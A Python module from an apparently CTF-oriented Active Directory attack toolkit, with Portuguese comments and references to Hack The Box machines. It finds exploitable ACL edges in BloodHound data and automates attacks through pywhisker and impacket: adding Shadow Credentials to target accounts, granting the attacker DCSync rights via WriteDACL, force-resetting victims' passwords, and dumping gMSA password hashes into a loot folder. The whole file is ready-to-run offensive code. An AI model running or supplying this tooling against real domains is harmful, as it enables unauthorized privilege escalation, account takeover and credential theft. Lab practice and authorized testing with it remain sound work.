"""
ACL abuse module.
Técnicas: GenericWrite → Shadow Credentials / SPN abuse,
           WriteDACL → grant DCSync rights,
           ForceChangePassword.
Referência: hercules.htb writeup — Shadow Credentials via pywhisker.
"""
import subprocess
import re
from pathlib import Path
from rich.console import Console

console = Console()


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.stdout:
        console.print(r.stdout, end="")
    if r.returncode != 0 and r.stderr:
        console.print(f"[red]{r.stderr}[/red]", end="")
    return r.returncode, r.stdout, r.stderr


def check_acl_edges(bloodhound_dir: Path) -> list[dict]:
    """
    Extrai edges de ACL críticos dos JSONs do BloodHound:
    GenericWrite, WriteDACL, WriteOwner, ForceChangePassword, AddMember.
    """
    import json
    edges = []
    critical = {
        "GenericWrite", "WriteDACL", "WriteOwner",
        "ForceChangePassword", "AddMember", "GenericAll",
        "Owns", "AllExtendedRights",
    }
    for jf in bloodhound_dir.glob("*.json"):
        try:
            data = json.loads(jf.read_text())
            for item in data.get("data", []):
                label = item.get("label", item.get("EdgeProps", {}).get("isacl", ""))
                if str(label) in critical or any(e in str(item) for e in critical):
                    src = item.get("source", item.get("StartNode", "?"))
                    dst = item.get("target", item.get("EndNode", "?"))
                    edges.append({"edge": label, "from": src, "to": dst})
        except Exception:
            pass
    if edges:
        console.print(f"\n[bold yellow][!] {len(edges)} ACL edge(s) crítico(s) encontrado(s):[/bold yellow]")
        for e in edges[:20]:
            console.print(f"  [cyan]{e['from']}[/cyan] --[red]{e['edge']}[/red]--> [cyan]{e['to']}[/cyan]")
    return edges


def shadow_credentials(domain: str, dc: str, attacker_user: str,
                        attacker_pass: str | None, attacker_hash: str | None,
                        target_user: str, loot_dir: Path,
                        dry_run: bool = False) -> Path | None:
    """
    pywhisker — adiciona KeyCredential na conta alvo (requer GenericWrite/GenericAll).
    Gera PFX que permite auth sem senha (Shadow Credentials).
    Ref: hercules.htb writeup.
    """
    console.print(f"\n[red][*] Shadow Credentials → alvo: {target_user}[/red]")
    console.print("[yellow][!] Requer: GenericWrite ou GenericAll sobre a conta alvo.[/yellow]")

    out = loot_dir / "adcs"
    out.mkdir(parents=True, exist_ok=True)
    pfx_name = f"shadow_{target_user.replace('@','_')}"

    cmd = [
        "python3", "-m", "pywhisker",
        "-d", domain, "--dc-ip", dc,
        "-u", attacker_user,
        "-t", target_user,
        "--action", "add",
        "--filename", str(out / pfx_name),
    ]
    if attacker_pass:
        cmd += ["-p", attacker_pass]
    elif attacker_hash:
        lm, nt = _split_hash(attacker_hash)
        cmd += ["--hashes", f"{lm}:{nt}"]

    rc, stdout, _ = _run(cmd, dry_run)
    pfx = out / f"{pfx_name}.pfx"

    if dry_run:
        console.print(f"[dim][dry-run] PFX Shadow → {pfx}[/dim]")
        return pfx

    if pfx.exists():
        console.print(f"[green][+] Shadow Credentials PFX → {pfx}[/green]")
        return pfx

    console.print("[red][-] pywhisker falhou. Verificar permissão GenericWrite.[/red]")
    return None


def writedacl_grant_dcsync(domain: str, dc: str, attacker_user: str,
                            attacker_pass: str | None, attacker_hash: str | None,
                            target_dn: str, dry_run: bool = False) -> bool:
    """
    Usa WriteDACL para conceder direitos DCSync (DS-Replication-*) ao attacker_user.
    Ref: impacket dacledit.py.
    """
    console.print(f"\n[red][*] WriteDACL → concedendo DCSync rights a {attacker_user}[/red]")
    console.print("[yellow][!] Event IDs: 5136 (directory service object modified)[/yellow]")

    creds = f"{domain}/{attacker_user}"
    cmd = [
        "impacket-dacledit",
        "-action", "write",
        "-rights", "DCSync",
        "-principal", attacker_user,
        "-target-dn", target_dn,
        "-dc-ip", dc,
    ]
    if attacker_pass:
        cmd += ["-p", attacker_pass]
    elif attacker_hash:
        lm, nt = _split_hash(attacker_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]
    cmd.append(creds)

    rc, _, _ = _run(cmd, dry_run)
    if dry_run or rc == 0:
        console.print(f"[green][+] DCSync rights concedidos a {attacker_user}.[/green]")
        return True
    return False


def force_change_password(domain: str, dc: str, attacker_user: str,
                           attacker_pass: str | None, attacker_hash: str | None,
                           target_user: str, new_pass: str = "Pillage123!",
                           dry_run: bool = False) -> bool:
    """
    ForceChangePassword — altera senha do alvo sem conhecer a atual.
    """
    console.print(f"\n[yellow][*] ForceChangePassword → {target_user} = '{new_pass}'[/yellow]")

    cmd = ["impacket-changepasswd",
           f"{domain}/{target_user}",
           "-dc-ip", dc,
           "-newpass", new_pass,
           "-altuser", f"{domain}/{attacker_user}",
           ]
    if attacker_pass:
        cmd += ["-altpass", attacker_pass]
    elif attacker_hash:
        lm, nt = _split_hash(attacker_hash)
        cmd += ["-althash", f"{lm}:{nt}"]

    rc, _, _ = _run(cmd, dry_run)
    if dry_run or rc == 0:
        console.print(f"[green][+] Senha alterada: {target_user}:{new_pass}[/green]")
        return True
    return False


def gmsa_dump(domain: str, dc: str, user: str, password: str | None,
              ntlm_hash: str | None, loot_dir: Path,
              dry_run: bool = False) -> dict[str, str]:
    """
    gMSADumper.py — dump de senhas de Group Managed Service Accounts.
    Requer permissão de leitura sobre msDS-ManagedPassword.
    Ref: pirate.htb, nanocorp.htb writeups.
    """
    console.print(f"\n[cyan][*] gMSA dump — {domain}[/cyan]")
    out = loot_dir / "hashes" / "gmsa.txt"
    out.parent.mkdir(parents=True, exist_ok=True)

    import shutil
    tool = (shutil.which("gMSADumper.py")
            or "/home/hexnullbyte/Labs/HTB/CPTS/content/users/gMSADumper/gMSADumper.py"
            or "/opt/gMSADumper/gMSADumper.py")

    cmd = ["python3", tool, "-d", domain, "-l", dc]
    if password:
        cmd += ["-u", user, "-p", password]
    elif ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-u", user, "-k", "-hashes", f"{lm}:{nt}"]

    rc, stdout, _ = _run(cmd, dry_run)

    hashes: dict[str, str] = {}
    if not dry_run and rc == 0:
        out.write_text(stdout)
        for line in stdout.splitlines():
            m = re.match(r"(\S+)\s*:::.*?([0-9a-f]{32})", line, re.IGNORECASE)
            if m:
                hashes[m.group(1)] = m.group(2)
        if hashes:
            console.print(f"[green][+] {len(hashes)} gMSA hash(es) coletado(s) → {out}[/green]")
        else:
            console.print("[yellow][!] Nenhuma gMSA account acessível com este usuário.[/yellow]")

    return hashes


def gmsa_dump_nxc(domain: str, dc: str, user: str,
                  password: str | None, ntlm_hash: str | None,
                  loot_dir: Path, use_kerberos: bool = False,
                  dry_run: bool = False) -> dict[str, str]:
    """
    Dump gMSA via nxc --gmsa (alternativa robusta ao gMSADumper.py).
    Suporta autenticação Kerberos com -k (útil pós-relay/ticket).
    Ref: pirate.htb — nxc ldap --gmsa -k após obter ticket de gMSA_CA_prod$.
    """
    console.print(f"\n[cyan][*] gMSA dump via nxc → {dc}[/cyan]")
    out = loot_dir / "hashes" / "gmsa_nxc.txt"
    out.parent.mkdir(parents=True, exist_ok=True)

    cmd = ["nxc", "ldap", dc, "-d", domain, "--gmsa"]
    if use_kerberos:
        cmd += ["-k"]
        console.print("[dim]    Modo Kerberos (-k) — usando KRB5CCNAME do ambiente.[/dim]")
    elif password:
        cmd += ["-u", user, "-p", password]
    elif ntlm_hash:
        cmd += ["-u", user, "-H", ntlm_hash]

    rc, stdout, _ = _run(cmd, dry_run)

    hashes: dict[str, str] = {}
    if not dry_run and stdout:
        out.write_text(stdout)
        for line in stdout.splitlines():
            m = re.search(r"(\S+)\s+\(GMSA\)[^\n]*?([0-9a-f]{32})", line, re.IGNORECASE)
            if m:
                hashes[m.group(1)] = m.group(2)
        if hashes:
            console.print(f"[green][+] {len(hashes)} gMSA hash(es) (nxc) → {out}[/green]")
        else:
            console.print("[yellow][!] nxc --gmsa: nenhuma conta acessível.[/yellow]")

    return hashes


def _split_hash(h: str) -> tuple[str, str]:
    if ":" in h:
        parts = h.split(":")
        return (parts[0] or "aad3b435b51404eeaad3b435b51404ee"), parts[-1]
    return "aad3b435b51404eeaad3b435b51404ee", h
